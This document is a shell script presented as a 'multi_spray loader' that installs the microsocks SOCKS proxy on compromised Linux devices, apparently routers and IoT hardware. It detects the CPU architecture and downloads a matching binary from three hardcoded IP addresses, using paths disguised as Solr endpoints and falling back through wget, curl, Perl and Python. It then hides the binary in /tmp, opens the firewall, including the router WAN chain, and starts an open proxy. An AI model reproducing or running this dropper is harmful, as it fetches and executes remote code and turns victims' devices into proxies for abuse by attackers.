#!/bin/sh
# Clean POSIX sh microsocks installer/launcher (multi_spray loader).
# Usage: sh spray_l.sh <port> <user> <pass>
P="${1:-38471}"
U="${2:-REDACTED}"
PW="${3:-REDACTED}"

case "$P" in *[!0-9]*|'') P=38471 ;; esac
if [ "$P" -lt 1024 ] 2>/dev/null || [ "$P" -gt 65535 ] 2>/dev/null; then P=38471; fi
case "$U" in *[!a-zA-Z0-9]*|'') U="REDACTED" ;; esac
case "$PW" in *[!a-zA-Z0-9]*|'') PW="REDACTED" ;; esac
[ ${#U} -le 64 ] || U="REDACTED"
[ ${#PW} -le 64 ] || PW="REDACTED"

DEST="/tmp/.mspr_${P}"

if ps 2>/dev/null | grep -F "$DEST" | grep -v grep >/dev/null 2>&1; then
    exit 0
fi

M="$(uname -m 2>/dev/null)"
case "$M" in
    mipsel*|mips64el*) A=mipsel ;;
    mips*|mips64*)
        EB=$(od -An -tu1 -j5 -N1 /bin/sh 2>/dev/null | tr -d ' \n')
        if [ "$EB" = "1" ]; then A=mipsel; else A=mips; fi
        ;;
    arm*|aarch64) A=arm ;;
    *) A=x86_64 ;;
esac

dl_file() {
    u="$1"; o="$2"
    rm -f "$o"
    if command -v wget >/dev/null 2>&1; then
        wget -q -T 20 -O "$o" "$u" >/dev/null 2>&1
    fi
    if [ ! -s "$o" ] && command -v curl >/dev/null 2>&1; then
        curl -fsSL -m 30 -o "$o" "$u" >/dev/null 2>&1
    fi
    if [ ! -s "$o" ] && command -v perl >/dev/null 2>&1; then
        perl -MIO::Socket::INET -e 'my($u,$o)=@ARGV;$u=~m{^http://([^/:]+)(?::(\d+))?(/.*)$}or exit 1;my($h,$p,$pa)=($1,$2||80,$3);my$s=IO::Socket::INET->new(PeerAddr=>$h,PeerPort=>$p,Proto=>"tcp",Timeout=>15)or exit 1;$s->autoflush(1);print$s"GET $pa HTTP/1.0\r\nHost: $h\r\nConnection: close\r\n\r\n";my$d="";eval{local $SIG{ALRM}=sub{die};alarm(20);my$hd="";while($hd!~/\r\n\r\n/){my$n=sysread($s,my$b,1);last unless$n;$hd.=$b}return unless$hd=~m{ 200 };open(my$f,">",$o)or exit 1;binmode($f);my$buf;while(my$n=sysread($s,$buf,16384)){print$f$buf}close($f);alarm(0)};' "$u" "$o" >/dev/null 2>&1
    fi
    if [ ! -s "$o" ] && command -v python3 >/dev/null 2>&1; then
        python3 -c 'import sys,urllib.request;open(sys.argv[2],"wb").write(urllib.request.urlopen(sys.argv[1],timeout=20).read())' "$u" "$o" >/dev/null 2>&1
    fi
    return 0
}

TMP="${DEST}.t$$"
rm -f "$TMP"
OK=0
case "$A" in
    x86_64) URLS="http://128.203.237.37:8983/solr/spray_ms_x86_64_d7dd4c http://47.253.179.100:8983/solr/spray_ms_x86_64_d7dd4c http://167.99.165.71:8983/solr/spray_ms_x86_64_d7dd4c" ;;
    arm) URLS="http://128.203.237.37:8983/solr/spray_ms_arm_d7dd4c http://47.253.179.100:8983/solr/spray_ms_arm_d7dd4c http://167.99.165.71:8983/solr/spray_ms_arm_d7dd4c" ;;
    mips) URLS="http://128.203.237.37:8983/solr/spray_ms_mips_d7dd4c http://47.253.179.100:8983/solr/spray_ms_mips_d7dd4c http://167.99.165.71:8983/solr/spray_ms_mips_d7dd4c" ;;
    mipsel) URLS="http://128.203.237.37:8983/solr/spray_ms_mipsel_d7dd4c http://47.253.179.100:8983/solr/spray_ms_mipsel_d7dd4c http://167.99.165.71:8983/solr/spray_ms_mipsel_d7dd4c" ;;
esac

for U_URL in $URLS; do
    dl_file "$U_URL" "$TMP"
    SZ=$(wc -c < "$TMP" 2>/dev/null | tr -d ' \t\n')
    case "$SZ" in ''|*[!0-9]*) SZ=0 ;; esac
    if [ "$SZ" -gt 10000 ]; then
        if chmod 755 "$TMP" 2>/dev/null && mv -f "$TMP" "$DEST" 2>/dev/null; then
            OK=1
            break
        fi
    fi
    rm -f "$TMP"
done

if [ "$OK" != "1" ]; then
    rm -f "$TMP"
    exit 1
fi

for IB in iptables iptables-legacy; do
    if command -v "$IB" >/dev/null 2>&1; then
        "$IB" -C INPUT -p tcp --dport "$P" -j ACCEPT 2>/dev/null || "$IB" -I INPUT 1 -p tcp --dport "$P" -j ACCEPT 2>/dev/null || true
        "$IB" -C zone_wan_input -p tcp --dport "$P" -j ACCEPT 2>/dev/null || "$IB" -I zone_wan_input 1 -p tcp --dport "$P" -j ACCEPT 2>/dev/null || true
    fi
done

if [ -x "/tmp/.mspr_${P}" ]; then
    ( /tmp/.mspr_${P} -i 0.0.0.0 -p "$P" -u "$U" -P "$PW" </dev/null >/dev/null 2>&1 & )
fi
exit 0
